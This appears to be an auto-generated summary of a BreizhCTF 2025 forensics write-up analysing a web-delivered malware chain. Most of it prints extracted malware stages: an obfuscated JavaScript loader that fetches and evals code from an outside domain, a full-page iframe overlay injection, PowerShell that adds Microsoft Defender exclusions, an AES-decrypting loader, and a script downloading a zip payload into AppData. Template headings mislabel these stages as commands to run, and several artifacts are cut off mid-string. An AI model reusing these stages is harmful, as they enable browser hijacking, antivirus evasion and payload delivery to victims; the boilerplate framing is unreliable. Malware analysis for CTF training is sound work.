# clearlaw

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C91358538DE85EB2`
> Repository: BreizhCTF/breizhctf-2025
> Original path: forensic/clearlaw/solve/WRITEUP.md
> Source: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/forensic/clearlaw/solve/WRITEUP.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `malware_analysis`
**Platform:** Breizhctf 2025
**Difficulty:** 

## Description

Public breizhctf 2025 write-up for clearlaw.

## Concept

Public breizhctf 2025 write-up for clearlaw.

## Objective

Reproduce the documented solution for clearlaw and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

file, cyberchef

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** {"jsonrpc":"2.0","id":44,"result":"0x00000000000000000000000000000000000000000000000000000000000000200000000000000000000000000000000000000000000000000000000000000ae85a6e56755933527062323467587a42344e6a566d4e69677065324e76626e4e3049463877654445354e7a686b4e6a31624a7a557a4d7a41354e58566e5a6d4e73517963734a334a6c63334276626e4e6c5647556e4c4363784e6a45344d546c5a516c4a695331496e4c4363784e58527251575272575363734a334e6c626d516e4c43646b5a47566b505363734a7a49774e6a67344f445278596b52776148496e4c4363334e5445784d54425a596c4e766446516e4c4363764f45393059554a794c7a39684a79776e4e7a417a4e54517754576845553370514a79776e4e45645764465234555363734a3268306448427a4f6938765a476b6e4c4363314f5463774e7a426953486c465932676e4c4363794d6c64566455356e525363734a795a3061484a6c595751394a79776e646e6c7159576b794c6e6835656963734a306446564363734a7a45794e7a63354f44593461555a48576c64694a79776e6233426c626963734a334a51655746304a79776e61314a706448496e4c4363784f455a5764316843637963734a7a49305955467661315a474a313037587a42344e6a566d4e6a316d6457356a64476c766269677065334a6c64485679626942664d4867784f5463345a445937665474795a585231636d3467587a42344e6a566d4e6967704f33316d6457356a64476c76626942664d4867304e6d49784b463877654445775a47557a5a4

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
;(_0x247b2c, _0x4b004f = 'wp') => {  {    let _0x20bbde = new XMLHttpRequest()    return (      _0x20bbde.open(        'GET',        'https://divyjai2.xyz/8OtaBr/?added=' +          _0x247b2c +          '&thread=' +          _0x4b004f,        false      ),      _0x20bbde.send(null),      eval(_0x20bbde.responseText)    )  }}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
const url = 'https://divyjai2.xyz/bvxny6R6';
let iframe = document.createElement('iframe');
const remove_iframe = e => {
	'removetheiframe' == e.data && (iframe.parentNode.removeChild(iframe), document.body.removeAttribute('style'));
};
window.addEventListener('message', remove_iframe, !1);
const iframe_ready = e => {
		window.scrollTo(0, 0), iframe.style.display = 'block', iframe.style['margin-top'] = '', document.body.style.padding = '0', document.body.style.margin = '0', document.body.style.height = '0px', document.body.style.overflow = 'hidden', window.scrollTo(0, 0);
	}, create_iframe = () => {
		iframe.onload = iframe_ready, iframe.src = url, iframe.style.width = '100%', iframe.style.height = '100%', iframe.style.display = 'none', iframe.style.position = 'absolute', iframe.style['z-index'] = '99999999999', iframe.scrolling = 'no', document.head.parentNode.insertBefore(iframe, document.head);
	};
create_iframe();

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** function SOMGA {
    $t = Get-WmiObject Win32_PerfFormattedData_Counters_ThermalZoneInformation -Namespace "root\CIMV2"
    if ($t -ne $null) {
        foreach ($i in $t) {
            $c = $i.Temperature / 10.0
            $f = ($c * 9 / 5) + 32
            return ("{0:F2} C : {1:F2} F" -f $c, $f)
        }
    } else {
        [Environment]::Exit(1)
    }
}

SOMGA;

Set-Clipboard -Value " "

Add-MpPreference -ExclusionPath "$env:USERPROFILE\AppData"
Add-MpPreference -ExclusionPath "C:\ProgramData"

function FxC {
    param (
        [string]$p
    )
    $x = Get-MpPreference | Select-Object -ExpandProperty ExclusionPath
    return $x -contains $p
}

$z1 = "$env:USERPROFILE\AppData"
$z2 = "C:\ProgramData"

do {
    Start-Sleep -Seconds 1
} until ((FxC -p $z1) -and (FxC -p $z2))

$x2fM3d = [ScriptBlock]::Create((('G'+'e'+'t') + '-' + ('D'+'a'+'t'+'e')))
$w9eR1a = ("ZgB1AG4AYwB0AGkAbwBuACAAQQB7AHAAYQByAGEAbQAoACQAeAApADsAJABiAD0ATgBlAHcALQBPAGIAagBlAGMAdAAgAEIAeQB0AGUAWwBdACgAJAB4AC4ATABlAG4AZwB0AGgALwAyACkAOwBmAG8AcgAoACQAaQA9ADAAOwAkAGkALQBsAHQAJABiAC4ATABlAG4AZwB0AGgAOwAkAGkAKwArACkAewAkAGIAWwAkAGkAXQA9AFsAQwBvAG4AdgBlAHIAdABdADoAOgBUAG8AQgB5AHQAZQAoACQAeAAuAFMAdQBiAHMAdAByAGkAbg

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
function A {
    param($x);
    $b = New - Object Byte[]($x.Length / 2);
    for($i = 0;
    $i - lt$b.Length;
    $i++) {
        $b[$i] = [Convert]::ToByte($x.Substring($i * 2, 2), 16)
    };
    $b
}

function B {
    param([Parameter(Mandatory = $true)][string]$e, [Parameter(Mandatory = $true)][string]$k, [Parameter(Mandatory = $true)][string]$v);
    $d = New - Object System.Text.UTF8Encoding;
    $c = [Convert]::FromBase64String($e);
    $a = New - Object System.Security.Cryptography.AesManaged;
    $a.Mode = [System.Security.Cryptography.CipherMode]::CBC;
    $a.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7;
    $a.KeySize = 128;
    $a.BlockSize = 128;
    $a.Key = $d.GetBytes($k);
    $a.IV = A $v;
    $t = $a.CreateDecryptor();
    $p = $t.TransformFinalBlock($c, 0, $c.Length);
    $d.GetString($p)
}

$k = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("SjVQRWI2WEpmbXlLVXF2Nw=="))
$v = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String("YWM0NTlmNjQyMTFmY2Q4NTFjZjBmNTdjMjQzMDEyNzA="))
$E = 'rVwLgwiuBZGU5HUIXZIvesqBkLc8HAk4qo+OPjXm0ZmxI3SRgfTrYFIY6Q4QY/MZGt/iL7NUcbgwEAYuoMY1wG9tVI7j+LI11TNNzwPMZHL7N26gpveX+OXmh

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** $XxZ = {
    $Rz = Get-Random -Minimum 3100 -Maximum 5100
    Start-Sleep -Milliseconds $Rz
    $Pz = 'Tls12, Tls11, Tls, Ssl3'
    $Sz = $Pz -split ', ' | ForEach-Object { [Net.SecurityProtocolType]::$_ } | ForEach-Object -Begin { $Vz = 0 } -Process { $Vz = $Vz -bor $_ } -End { $Vz }
    [Net.ServicePointManager]::SecurityProtocol = $Sz
    $Mz = (Get-Process -Id $PID | Select-Object @{Name='Zz'; Expression={($_.ws / 1MB)}}).Zz
    if ($Mz -lt 250) { $Nz = 'b' * 300MB }
    Add-Type -AssemblyName System.Net.Http
    Add-Type -AssemblyName System.IO.Compression.FileSystem
    $Hz = New-Object System.Net.Http.HttpClient
    $Uz = 'https://downloaddining.rest/df/ENC'
    $Kz = [System.IO.Path]::GetRandomFileName() + '.zip'
    $Qz = [System.IO.Path]::Combine([System.IO.Path]::GetTempPath(), $Kz)
    $Bz = $Hz.GetByteArrayAsync($Uz)
    $Bz.Wait()
    [System.IO.File]::WriteAllBytes($Qz, $Bz.Result)
    $Fz = [System.IO.Path]::Combine([System.Environment]::GetFolderPath('ApplicationData'), [System.IO.Path]::GetRandomFileName())
    [System.IO.Directory]::CreateDirectory($Fz)
    Start-Sleep -Milliseconds $Rz
    [System.IO.Compression.ZipFile]::ExtractToDirectory($Qz, $Fz)
    Start-S

## Source

- Repository: `BreizhCTF/breizhctf-2025`
- Path: `forensic/clearlaw/solve/WRITEUP.md`
- Commit: `a01a4f3b2a3c6df7f89a9176078272046fc1e118`
- URL: https://github.com/BreizhCTF/breizhctf-2025/blob/a01a4f3b2a3c6df7f89a9176078272046fc1e118/forensic/clearlaw/solve/WRITEUP.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
